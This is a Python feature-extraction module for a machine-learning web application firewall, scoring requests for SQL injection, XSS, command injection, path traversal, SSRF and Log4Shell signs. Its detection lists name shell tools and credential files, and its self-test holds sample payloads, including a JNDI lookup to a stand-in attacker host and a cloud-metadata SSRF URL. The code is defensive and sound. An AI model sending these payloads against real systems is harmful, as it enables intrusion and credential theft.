"""
AIWAF - High-Performance Layer-7 Feature Engineering Engine

Single source of truth for extracting structural, statistical, lexical,
and threat-based features across URLs, request bodies, and headers.
Used identically during training and real-time middleware inference.
"""

from __future__ import annotations

import math
import re
from collections import Counter
from typing import Any, Dict, List, Optional
from urllib.parse import parse_qs, unquote_plus, urlparse

import pandas as pd

# common sql injection keywords and fragments
_SQL_KEYWORDS = frozenset([
    "select", "union", "insert", "update", "delete", "drop", "create",
    "alter", "truncate", "from", "where", "having", "group by", "order by",
    "join", "sleep", "benchmark", "waitfor", "delay", "1=1", "or 1",
    "and 1", "--", "/*", "*/", "xp_", "sp_", "exec(", "execute(",
    "cast(", "convert(", "char(", "nchar(", "varchar", "declare",
])

# xss tags, event handlers, and javascript functions
_XSS_KEYWORDS = frozenset([
    "<script", "</script>", "javascript:", "vbscript:", "onload=", "onerror=",
    "onclick=", "onmouseover=", "onfocus=", "onblur=", "onsubmit=",
    "alert(", "confirm(", "prompt(", "document.cookie", "document.write",
    "window.location", "eval(", "settimeout(", "setinterval(",
    "innerhtml", "outerhtml", "<iframe", "<img", "src=javascript",
    "expression(", "<svg", "<math", "data:text/html",
])

# command injection signatures and linux binaries
_CMD_KEYWORDS = frozenset([
    "cmd", "/bin/sh", "/bin/bash", "/etc/passwd", "/etc/shadow",
    "wget ", "curl ", "nc ", "netcat", "ncat", "bash -", "sh -c",
    "python -c", "perl -e", "ruby -e", "php -r", "powershell",
    "whoami", "uname", "id;", "ls -", "cat /", "rm -", "chmod ",
    "chown ", "sudo ", "su -", "|bash", "|sh", "; bash", "; sh",
    "system(", "passthru(", "popen(", "proc_open(", "shell_exec(",
])

# directory traversal and sensitive file targets
_PATH_TRAVERSAL = frozenset([
    "../", "..\\", ".../", "%2e%2e", "%2f", "....//", "..%2f",
    "%252e%252e", "/etc/", "/proc/", "/var/", "/tmp/",
    "c:\\windows", "c:/windows", "\\system32", "win.ini", "boot.ini",
])

# modern attack patterns: ssrf, log4j, jwt none algorithm, graphql introspection, xxe
_MODERN_THREAT_KEYWORDS = frozenset([
    "${jndi:", "ldap://", "rmi://", "dns://", "corba://",
    "169.254.169.254", "metadata.google", "metadata.internal",
    "__schema", "__typename", "introspectionquery",
    "alg:none", "alg: none", "alg:\"none\"", "\"alg\": \"none\"",
    "<!entity", "<!doctype", "system \"file:", "system 'file:",
    "bearer none", "aws:meta-data", "security-credentials"
])

# regex to detect url shorteners
_SHORTENING_SERVICES = re.compile(
    r"bit\.ly|goo\.gl|tinyurl|ow\.ly|t\.co|is\.gd|cli\.gs|yfrog\.com|"
    r"migre\.me|ff\.im|tiny\.cc|url4\.eu|tr\.im|short\.to|ping\.fm|"
    r"post\.ly|bkite\.com|snipr\.com|loopt\.us|doiop\.com|short\.ie|"
    r"kl\.am|wp\.me|rubyurl\.com|lnkd\.in|db\.tt|qr\.ae|adf\.ly|"
    r"bitly\.com|cur\.lv|q\.gs|bc\.vc|cutt\.us|yourls\.org|v\.gd",
    re.I,
)

# executable and script extensions
_DANGEROUS_EXTENSIONS = frozenset([
    ".php", ".asp", ".aspx", ".jsp", ".cgi", ".pl", ".py", ".rb",
    ".sh", ".bash", ".exe", ".bat", ".cmd", ".ps1", ".vbs",
])


# safely convert any input to clean string without nan errors
def _safe_str(value: Any) -> str:
    if value is None:
        return ""
    try:
        if pd.isna(value):
            return ""
    except (TypeError, ValueError):
        pass
    return str(value).strip()


# handle nested url encoding like %252e%252e
def _deep_unquote(text: str, max_depth: int = 3) -> str:
    current = text
    for _ in range(max_depth):
        decoded = unquote_plus(current)
        if decoded == current:
            break
        current = decoded
    return current


# calculate character distribution randomness
def _shannon_entropy(text: str) -> float:
    if not text:
        return 0.0
    freq = Counter(text)
    length = len(text)
    return -sum((c / length) * math.log2(c / length) for c in freq.values())


# match keyword counts against target text
def _count_keyword_hits(text: str, keyword_set: frozenset) -> int:
    lower = text.lower()
    return sum(1 for kw in keyword_set if kw in lower)


class URLFeatures:
    def __init__(self, url: str):
        self.raw = _safe_str(url)
        self.decoded = _deep_unquote(self.raw)
        try:
            self.parsed = urlparse(self.raw)
        except Exception:
            self.parsed = urlparse("")

    # basic url length and structure
    def url_length(self) -> int: return len(self.raw)
    def hostname_length(self) -> int: return len(self.parsed.netloc)
    def path_length(self) -> int: return len(self.parsed.path)
    def query_length(self) -> int: return len(self.parsed.query)

    # special character counts
    def num_dots(self) -> int: return self.raw.count(".")
    def num_hyphens(self) -> int: return self.raw.count("-")
    def num_underscores(self) -> int: return self.raw.count("_")
    def num_slashes(self) -> int: return self.parsed.path.count("/")
    def num_double_slashes(self) -> int: return self.raw.count("//")
    def num_question_marks(self) -> int: return self.raw.count("?")
    def num_equals(self) -> int: return self.raw.count("=")
    def num_ampersands(self) -> int: return self.raw.count("&")
    def num_at_signs(self) -> int: return self.raw.count("@")
    def num_semicolons(self) -> int: return self.raw.count(";")

    # url encoding indicators
    def num_percent(self) -> int: return self.raw.count("%")
    def is_encoded(self) -> int: return int("%" in self.raw)
    def double_encoded(self) -> int: return int("%25" in self.raw.lower())

    # character distributions
    def digit_count(self) -> int: return sum(c.isdigit() for c in self.raw)
    def letter_count(self) -> int: return sum(c.isalpha() for c in self.raw)
    def special_char_count(self) -> int:
        return len(re.sub(r"[a-zA-Z0-9]", "", self.raw))

    def unusual_char_ratio(self) -> float:
        if not self.raw:
            return 0.0
        unusual = re.sub(r"[a-zA-Z0-9\s\-._/=?&:#@%+~]", "", self.raw)
        return len(unusual) / len(self.raw)

    # query parameters
    def num_query_params(self) -> int:
        q = self.parsed.query
        return 0 if not q else len(q.split("&"))

    def num_fragments(self) -> int:
        return int(bool(self.parsed.fragment))

    # entropy calculations
    def path_entropy(self) -> float:
        return _shannon_entropy(self.parsed.path)

    def query_entropy(self) -> float:
        return _shannon_entropy(self.parsed.query)

    # threat flags
    def uses_shortening_service(self) -> int:
        return int(bool(_SHORTENING_SERVICES.search(self.raw)))

    def has_dangerous_extension(self) -> int:
        path_lower = self.parsed.path.lower()
        return int(any(path_lower.endswith(ext) for ext in _DANGEROUS_EXTENSIONS))

    def sql_keyword_score(self) -> int:
        return _count_keyword_hits(self.decoded, _SQL_KEYWORDS)

    def xss_keyword_score(self) -> int:
        return _count_keyword_hits(self.decoded, _XSS_KEYWORDS)

    def cmd_keyword_score(self) -> int:
        return _count_keyword_hits(self.decoded, _CMD_KEYWORDS)

    def path_traversal_score(self) -> int:
        return _count_keyword_hits(self.decoded, _PATH_TRAVERSAL)

    def modern_threat_score(self) -> int:
        return _count_keyword_hits(self.decoded, _MODERN_THREAT_KEYWORDS)

    def http_count_in_url(self) -> int:
        return self.raw.lower().count("http")

    def extract(self) -> Dict[str, Any]:
        return {
            "url_length": self.url_length(),
            "hostname_length": self.hostname_length(),
            "path_length": self.path_length(),
            "query_length": self.query_length(),
            "num_dots": self.num_dots(),
            "num_hyphens": self.num_hyphens(),
            "num_underscores": self.num_underscores(),
            "num_slashes": self.num_slashes(),
            "num_double_slashes": self.num_double_slashes(),
            "num_question_marks": self.num_question_marks(),
            "num_equals": self.num_equals(),
            "num_ampersands": self.num_ampersands(),
            "num_at_signs": self.num_at_signs(),
            "num_semicolons": self.num_semicolons(),
            "num_percent": self.num_percent(),
            "is_encoded": self.is_encoded(),
            "double_encoded": self.double_encoded(),
            "digit_count": self.digit_count(),
            "letter_count": self.letter_count(),
            "special_char_count": self.special_char_count(),
            "unusual_char_ratio": self.unusual_char_ratio(),
            "num_query_params": self.num_query_params(),
            "num_fragments": self.num_fragments(),
            "path_entropy": self.path_entropy(),
            "query_entropy": self.query_entropy(),
            "uses_shortening_service": self.uses_shortening_service(),
            "has_dangerous_extension": self.has_dangerous_extension(),
            "sql_score_url": self.sql_keyword_score(),
            "xss_score_url": self.xss_keyword_score(),
            "cmd_score_url": self.cmd_keyword_score(),
            "path_traversal_score": self.path_traversal_score(),
            "modern_threat_score_url": self.modern_threat_score(),
            "http_count_in_url": self.http_count_in_url(),
        }


class BodyFeatures:
    def __init__(self, body: str):
        self.raw = _safe_str(body)
        self.decoded = _deep_unquote(self.raw)

    def body_length(self) -> int: return len(self.raw)
    def is_empty(self) -> int: return int(len(self.raw) == 0)

    def num_percent(self) -> int: return self.raw.count("%")
    def num_equals(self) -> int: return self.raw.count("=")
    def num_ampersands(self) -> int: return self.raw.count("&")
    def num_semicolons(self) -> int: return self.raw.count(";")
    def num_single_quotes(self) -> int: return self.raw.count("'")
    def num_double_quotes(self) -> int: return self.raw.count('"')
    def num_angle_brackets(self) -> int: return self.raw.count("<") + self.raw.count(">")
    def num_parens(self) -> int: return self.raw.count("(") + self.raw.count(")")

    def is_encoded(self) -> int: return int("%" in self.raw)
    def double_encoded(self) -> int: return int("%25" in self.raw.lower())

    def digit_count(self) -> int: return sum(c.isdigit() for c in self.raw)
    def letter_count(self) -> int: return sum(c.isalpha() for c in self.raw)
    def special_char_count(self) -> int:
        return len(re.sub(r"[a-zA-Z0-9\s]", "", self.raw))

    def body_entropy(self) -> float:
        return _shannon_entropy(self.raw)

    def num_params(self) -> int:
        if not self.raw:
            return 0
        return len(self.raw.split("&"))

    def sql_score_body(self) -> int:
        return _count_keyword_hits(self.decoded, _SQL_KEYWORDS)

    def xss_score_body(self) -> int:
        return _count_keyword_hits(self.decoded, _XSS_KEYWORDS)

    def cmd_score_body(self) -> int:
        return _count_keyword_hits(self.decoded, _CMD_KEYWORDS)

    def path_traversal_score_body(self) -> int:
        return _count_keyword_hits(self.decoded, _PATH_TRAVERSAL)

    def modern_threat_score_body(self) -> int:
        return _count_keyword_hits(self.decoded, _MODERN_THREAT_KEYWORDS)

    def extract(self) -> Dict[str, Any]:
        return {
            "body_length": self.body_length(),
            "body_is_empty": self.is_empty(),
            "body_num_percent": self.num_percent(),
            "body_num_equals": self.num_equals(),
            "body_num_ampersands": self.num_ampersands(),
            "body_num_semicolons": self.num_semicolons(),
            "body_num_single_quotes": self.num_single_quotes(),
            "body_num_double_quotes": self.num_double_quotes(),
            "body_num_angle_brackets": self.num_angle_brackets(),
            "body_num_parens": self.num_parens(),
            "body_is_encoded": self.is_encoded(),
            "body_double_encoded": self.double_encoded(),
            "body_digit_count": self.digit_count(),
            "body_letter_count": self.letter_count(),
            "body_special_char_count": self.special_char_count(),
            "body_entropy": self.body_entropy(),
            "body_num_params": self.num_params(),
            "sql_score_body": self.sql_score_body(),
            "xss_score_body": self.xss_score_body(),
            "cmd_score_body": self.cmd_score_body(),
            "path_traversal_score_body": self.path_traversal_score_body(),
            "modern_threat_score_body": self.modern_threat_score_body(),
        }


class HeaderFeatures:
    _METHOD_ORDER = ["GET", "HEAD", "OPTIONS", "POST", "PUT", "PATCH", "DELETE",
                     "CONNECT", "TRACE", "UNKNOWN"]

    _COMMON_CONTENT_TYPES = {
        "application/x-www-form-urlencoded": 0,
        "multipart/form-data": 1,
        "application/json": 2,
        "application/xml": 3,
        "text/xml": 4,
        "text/plain": 5,
        "application/octet-stream": 6,
    }

    def __init__(self, headers: Dict[str, str], method: str = "GET"):
        self.headers: Dict[str, str] = {
            k.lower().strip(): _safe_str(v) for k, v in (headers or {}).items()
        }
        self.method = _safe_str(method).upper().strip() or "UNKNOWN"

    def method_encoded(self) -> int:
        try:
            return self._METHOD_ORDER.index(self.method)
        except ValueError:
            return len(self._METHOD_ORDER) - 1

    def content_type_encoded(self) -> int:
        ct = self.headers.get("content-type", "").lower().split(";")[0].strip()
        return self._COMMON_CONTENT_TYPES.get(ct, 99)

    def content_type_mismatch(self) -> int:
        ct = self.headers.get("content-type", "").lower()
        is_form = "form" in ct or "json" in ct or "xml" in ct
        return int(is_form and self.method == "GET")

    def content_length(self) -> float:
        raw = self.headers.get("content-length", "0")
        m = re.search(r"(\d+)", raw)
        return float(m.group(1)) if m else 0.0

    def content_length_zero_post(self) -> int:
        return int(self.method == "POST" and self.content_length() == 0)

    def accept_unusual(self) -> int:
        accept = self.headers.get("accept", "")
        if not accept or accept in ("*/*", "text/html", "application/json",
                                    "text/plain", "application/xml"):
            return 0
        return int(not bool(re.match(r"^[\w\-\+\*/;=\s\.,qQ\d\.]+$", accept)))

    def has_cookie(self) -> int:
        return int("cookie" in self.headers)

    def cookie_length(self) -> int:
        return len(self.headers.get("cookie", ""))

    def cookie_num_pairs(self) -> int:
        c = self.headers.get("cookie", "")
        return len(c.split(";")) if c else 0

    def user_agent_length(self) -> int:
        return len(self.headers.get("user-agent", ""))

    def user_agent_suspicious(self) -> int:
        ua = self.headers.get("user-agent", "").lower()
        scanners = ["sqlmap", "nikto", "nmap", "masscan", "burpsuite",
                    "hydra", "metasploit", "zgrab", "nuclei", "dirbuster",
                    "gobuster", "wfuzz", "curl/", "python-requests", "wget/",
                    "libwww", "scanner", "fuzzer", "exploit", "jndi"]
        return int(any(s in ua for s in scanners))

    def user_agent_entropy(self) -> float:
        return _shannon_entropy(self.headers.get("user-agent", ""))

    def has_referer(self) -> int:
        return int("referer" in self.headers)

    def has_authorization(self) -> int:
        return int("authorization" in self.headers)

    def num_custom_headers(self) -> int:
        standard = {
            "host", "user-agent", "accept", "accept-encoding", "accept-language",
            "content-type", "content-length", "connection", "cookie",
            "referer", "origin", "cache-control", "pragma", "authorization"
        }
        return sum(1 for k in self.headers if k not in standard)

    def extract(self) -> Dict[str, Any]:
        return {
            "method_encoded": self.method_encoded(),
            "content_type_encoded": self.content_type_encoded(),
            "content_type_mismatch": self.content_type_mismatch(),
            "content_length": self.content_length(),
            "content_length_zero_post": self.content_length_zero_post(),
            "accept_unusual": self.accept_unusual(),
            "has_cookie": self.has_cookie(),
            "cookie_length": self.cookie_length(),
            "cookie_num_pairs": self.cookie_num_pairs(),
            "user_agent_length": self.user_agent_length(),
            "user_agent_suspicious": self.user_agent_suspicious(),
            "user_agent_entropy": self.user_agent_entropy(),
            "has_referer": self.has_referer(),
            "has_authorization": self.has_authorization(),
            "num_custom_headers": self.num_custom_headers(),
        }


class RequestFeatureExtractor:
    def __init__(
        self,
        url: str = "",
        body: str = "",
        headers: Optional[Dict[str, str]] = None,
        method: str = "GET",
    ):
        self.url_feats = URLFeatures(url)
        self.body_feats = BodyFeatures(body)
        self.header_feats = HeaderFeatures(headers or {}, method)

    def extract(self) -> Dict[str, Any]:
        features: Dict[str, Any] = {}
        features.update(self.url_feats.extract())
        features.update(self.body_feats.extract())
        features.update(self.header_feats.extract())

        # combined threat scores across url and body
        features["total_sql_score"] = (
            features["sql_score_url"] + features["sql_score_body"]
        )
        features["total_xss_score"] = (
            features["xss_score_url"] + features["xss_score_body"]
        )
        features["total_cmd_score"] = (
            features["cmd_score_url"] + features["cmd_score_body"]
        )
        features["total_modern_threat_score"] = (
            features["modern_threat_score_url"] + features["modern_threat_score_body"]
        )

        # binary trigger flag if any attack signature hits
        features["any_attack_indicator"] = int(
            features["total_sql_score"] > 0
            or features["total_xss_score"] > 0
            or features["total_cmd_score"] > 0
            or features["total_modern_threat_score"] > 0
            or features["path_traversal_score"] > 0
            or features["path_traversal_score_body"] > 0
            or features["user_agent_suspicious"] > 0
        )

        return features

    @classmethod
    def get_feature_names(cls) -> List[str]:
        dummy = cls()
        return list(dummy.extract().keys())


def extract_features_from_dataframe(df: pd.DataFrame) -> pd.DataFrame:
    print(f"Extracting features from {len(df):,} requests...")

    records = []
    row_dicts = df.to_dict(orient="records")

    for i, row in enumerate(row_dicts):
        headers: Dict[str, str] = {}
        for src_col, hdr_name in [
            ("host", "host"),
            ("cookie", "cookie"),
            ("accept", "accept"),
            ("user_agent", "user-agent"),
            ("content_length", "content-length"),
            ("content_length_raw", "content-length"),
            ("content_type", "content-type"),
            ("authorization", "authorization"),
            ("referer", "referer"),
        ]:
            val = row.get(src_col)
            if val is not None and not (isinstance(val, float) and math.isnan(val)):
                headers[hdr_name] = str(val)

        method = _safe_str(row.get("method", "GET"))
        url = _safe_str(row.get("url", ""))
        body = _safe_str(row.get("content", ""))

        extractor = RequestFeatureExtractor(url=url, body=body, headers=headers, method=method)
        records.append(extractor.extract())

        if (i + 1) % 20000 == 0:
            print(f"  Processed {i+1:,} / {len(df):,} records")

    print(f"Extracted {len(records[0])} features per sample.")
    return pd.DataFrame(records)


if __name__ == "__main__":
    test_cases = [
        {
            "label": "Normal GET Request",
            "url": "http://shop.example.com/product?id=42&category=shoes",
            "body": "",
            "method": "GET",
            "headers": {"host": "shop.example.com", "accept": "*/*", "user-agent": "Mozilla/5.0"},
        },
        {
            "label": "SQL Injection in URL",
            "url": "http://shop.example.com/login?user=admin'--&pass=x",
            "body": "",
            "method": "GET",
            "headers": {"host": "shop.example.com"},
        },
        {
            "label": "Modern Threat: SSRF & Cloud Metadata",
            "url": "http://api.internal/fetch?target=http://169.254.169.254/latest/meta-data/",
            "body": "",
            "method": "GET",
            "headers": {"host": "api.internal"},
        },
        {
            "label": "Modern Threat: Log4Shell Header Injection",
            "url": "http://shop.example.com/checkout",
            "body": "",
            "method": "POST",
            "headers": {"host": "shop.example.com", "user-agent": "${jndi:ldap://attacker.com/payload}"},
        },
    ]

    names = RequestFeatureExtractor.get_feature_names()
    print(f"Total features per vector: {len(names)}\n")

    for tc in test_cases:
        feats = RequestFeatureExtractor(
            url=tc["url"], body=tc["body"], headers=tc["headers"], method=tc["method"]
        ).extract()
        print(f"--- {tc['label']} ---")
        for k in ["total_sql_score", "path_traversal_score", "total_modern_threat_score", "user_agent_suspicious", "any_attack_indicator"]:
            print(f"  {k:30s}: {feats[k]}")
        print()